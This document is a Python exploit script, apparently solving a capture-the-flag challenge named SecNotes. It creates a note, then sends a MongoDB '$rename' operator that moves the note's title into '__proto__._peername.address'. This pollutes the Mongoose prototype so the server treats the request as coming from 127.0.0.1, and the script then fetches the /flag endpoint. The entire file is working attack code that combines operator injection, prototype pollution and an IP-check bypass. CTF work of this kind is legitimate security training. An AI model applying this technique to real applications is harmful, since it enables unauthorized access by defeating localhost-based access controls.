#!/usr/bin/env python3

import argparse
import requests


def main() -> None:
    parser = argparse.ArgumentParser(
        description="Exploit Mongoose prototype pollution in SecNotes"
    )
    parser.add_argument(
        "url",
        help="Challenge URL, for example http://94.237.x.x:12345"
    )
    args = parser.parse_args()

    base_url = args.url.rstrip("/")
    session = requests.Session()

    # The value that eventually becomes _peername.address.
    create_response = session.post(
        f"{base_url}/create",
        json={
            "title": "127.0.0.1",
            "content": "prototype-pollution"
        },
        timeout=10
    )
    create_response.raise_for_status()

    note = create_response.json()
    note_id = note["_id"]

    print(f"[+] Created note: {note_id}")

    # Rename the database field into a dangerous __proto__ path.
    update_response = session.post(
        f"{base_url}/update",
        json={
            "noteId": note_id,
            "$rename": {
                "title": "__proto__._peername.address"
            }
        },
        timeout=10
    )

    print(f"[*] Update status: {update_response.status_code}")
    print(f"[*] Update response: {update_response.text}")

    # Force Mongoose to hydrate the malicious document.
    load_response = session.get(
        f"{base_url}/get/{note_id}",
        timeout=10
    )

    print(f"[*] Load status: {load_response.status_code}")
    print(f"[*] Load response: {load_response.text}")

    # Node's socket remoteAddress getter should now use polluted _peername.
    flag_response = session.get(
        f"{base_url}/flag",
        timeout=10
    )

    print(f"[*] Flag status: {flag_response.status_code}")
    print(f"[+] Flag response: {flag_response.text}")


if __name__ == "__main__":
    main()
